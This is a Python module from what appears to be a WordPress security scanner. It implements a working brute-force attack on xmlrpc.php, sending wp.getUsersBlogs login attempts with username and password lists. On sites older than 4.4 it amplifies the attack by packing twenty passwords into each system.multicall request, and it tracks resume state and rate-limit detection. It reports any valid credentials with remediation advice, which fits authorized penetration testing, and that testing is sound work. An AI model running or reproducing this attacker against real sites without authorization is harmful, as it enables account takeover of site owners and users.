"""
XML-RPC attacker — uses wp.getUsersBlogs to test credentials.

Success: status 200 AND <methodResponse> in body AND no <fault> element.
Rate limiting: 3 consecutive 429/403 responses → detected.
"""
from __future__ import annotations

import re
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

import httpx

from plecost.engine.context import ScanContext
from plecost.engine.http_client import PlecostHTTPClient
from plecost.models import Finding, Severity
from plecost.modules import brute_force as _bf
from plecost.modules.brute.base import BaseAttacker
from plecost.modules.brute.resume import open_resume


def _mask_password(pw: str) -> str:
    """Mask password for evidence: show first and last char only."""
    if len(pw) <= 3:
        return pw[:1] + "***"
    return pw[:1] + "***" + pw[-1:]

_PAYLOAD_TEMPLATE = """<?xml version="1.0" encoding="UTF-8"?>
<methodCall>
  <methodName>wp.getUsersBlogs</methodName>
  <params>
    <param><value><string>{username}</string></value></param>
    <param><value><string>{password}</string></value></param>
  </params>
</methodCall>"""

_HEADERS = {"Content-Type": "application/xml"}
_RATE_LIMIT_THRESHOLD = 3
_VECTOR = "xmlrpc"  # key in the resume state
_MULTICALL_BATCH = 20
_MAX_XML_BYTES = 1_048_576
_MULTICALL_CALL = (
    "<value><struct>"
    "<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>"
    "<member><name>params</name><value><array><data>"
    "<value><string>{username}</string></value><value><string>{password}</string></value>"
    "</data></array></value></member></struct></value>"
)


def _multicall_payload(username: str, passwords: list[str]) -> str:
    calls = "".join(
        _MULTICALL_CALL.format(username=escape(username), password=escape(pw)) for pw in passwords
    )
    return (
        '<?xml version="1.0" encoding="UTF-8"?><methodCall><methodName>system.multicall</methodName>'
        f"<params><param><value><array><data>{calls}</data></array></value></param></params></methodCall>"
    )


def _multicall_results(body: bytes, expected: int) -> list[bool] | None:
    """One bool per call (True = login ok); None when the response is oversized or malformed."""
    if len(body) >= _MAX_XML_BYTES:
        return None
    try:
        root = ET.fromstring(body)
    except ET.ParseError:
        return None
    items = root.findall("./params/param/value/array/data/value")
    if len(items) != expected:
        return None
    # a failed login is a <struct> with faultCode; a good one is an <array> of blogs
    return [item.find("array") is not None for item in items]


def _version_below_4_4(version: str | None) -> bool:
    m = re.match(r"(\d+)\.(\d+)", version or "")
    return m is not None and (int(m.group(1)), int(m.group(2))) < (4, 4)


class XMLRPCAttacker(BaseAttacker):
    """Brute-force via XML-RPC wp.getUsersBlogs method."""

    async def _post(self, http: PlecostHTTPClient, url: str, payload: str) -> httpx.Response:
        async for attempt in _bf.make_retrying():
            with attempt:
                return await http.post(url, content=payload.encode("utf-8"), headers=_HEADERS)
        raise AssertionError("unreachable")  # reraise=True: the loop returns or raises

    async def attack(
        self,
        ctx: ScanContext,
        http: PlecostHTTPClient,
        usernames: list[str],
        passwords: list[str],
    ) -> list[Finding]:
        xmlrpc_url = f"{ctx.url}/xmlrpc.php"
        found: list[tuple[str, str]] = []  # (user, masked password)
        rate_limit_hits = 0
        rate_limited = False
        state = open_resume(ctx, passwords)
        if state is not None:
            found.extend(state.found.get(_VECTOR, []))

        use_multicall = False
        if ctx.opts.brute_force_xmlrpc_multicall:
            if _version_below_4_4(ctx.wordpress_version):
                use_multicall = True
            else:
                ctx.add_error(
                    "brute", xmlrpc_url,
                    f"system.multicall brute force needs a detected WordPress < 4.4 "
                    f"(detected: {ctx.wordpress_version or 'unknown'}); using one login per request",
                    "exception",
                )
        step = _MULTICALL_BATCH if use_multicall else 1

        try:
            for username in sorted(usernames):
                if rate_limited:
                    break
                gap = False  # counter only moves as a contiguous prefix of definite answers
                start = state.start_index(_VECTOR, username) if state else 0
                for idx in range(start, len(passwords), step):
                    if rate_limited:
                        break
                    chunk = passwords[idx:idx + step]
                    try:
                        if use_multicall:
                            r = await self._post(http, xmlrpc_url, _multicall_payload(username, chunk))
                        else:
                            r = await self._post(http, xmlrpc_url, _PAYLOAD_TEMPLATE.format(
                                username=escape(username), password=escape(chunk[0])))
                        if r.status_code in (429, 403):
                            gap = True
                            rate_limit_hits += 1
                            if rate_limit_hits >= _RATE_LIMIT_THRESHOLD:
                                rate_limited = True
                            continue
                        rate_limit_hits = 0
                        if use_multicall:
                            results = _multicall_results(r.content, len(chunk)) if r.status_code == 200 else None
                            if results is None:
                                gap = True
                                continue
                            hits = [pw for pw, ok in zip(chunk, results) if ok]
                        else:
                            # Success: valid XML-RPC response with <methodResponse> and no <fault>
                            ok = (
                                r.status_code == 200
                                and "<methodResponse>" in r.text
                                and "<fault>" not in r.text
                            )
                            hits = chunk if ok else []
                        for pw in hits:
                            found.append((username, _mask_password(pw)))
                            if state is not None:
                                state.add_found(_VECTOR, username, _mask_password(pw))
                        if state is not None and not gap:
                            state.done(_VECTOR, username, idx + len(chunk))
                    except httpx.TransportError:
                        gap = True
                        rate_limit_hits += 1
                        if rate_limit_hits >= _RATE_LIMIT_THRESHOLD:
                            rate_limited = True
                    except Exception:
                        gap = True
        finally:
            if state is not None:
                state.flush()  # also on cancellation / total_timeout

        findings: list[Finding] = []
        if found:
            cred_list = "\n".join(f"  • {u} / {p}" for u, p in found)
            findings.append(Finding(
                id="PC-BRUTE-001", remediation_id="REM-BRUTE-001",
                title="Valid credentials found via XML-RPC brute force",
                severity=Severity.CRITICAL,
                description=(
                    f"Brute force via XML-RPC found {len(found)} valid credential pair(s)."
                ),
                evidence={"url": xmlrpc_url, "credentials": cred_list},
                remediation=(
                    "Change found passwords immediately. Disable XML-RPC if not needed. "
                    "Enable 2FA and implement account lockout."
                ),
                references=["https://kinsta.com/blog/xmlrpc-php/#xmlrpc-brute-force-attacks"],
                cvss_score=9.8, module="brute"
            ))

        if rate_limited and not found:
            findings.append(Finding(
                id="PC-BRUTE-004", remediation_id="REM-BRUTE-004",
                title="XML-RPC brute force protection confirmed",
                severity=Severity.INFO,
                description=(
                    "Rate limiting or blocking was detected on the XML-RPC endpoint "
                    "after repeated authentication attempts. Protection is active."
                ),
                evidence={"url": xmlrpc_url, "consecutive_blocks": str(rate_limit_hits)},
                remediation="No action required. Rate limiting is a positive security control.",
                references=[],
                cvss_score=0.0, module="brute"
            ))

        return findings
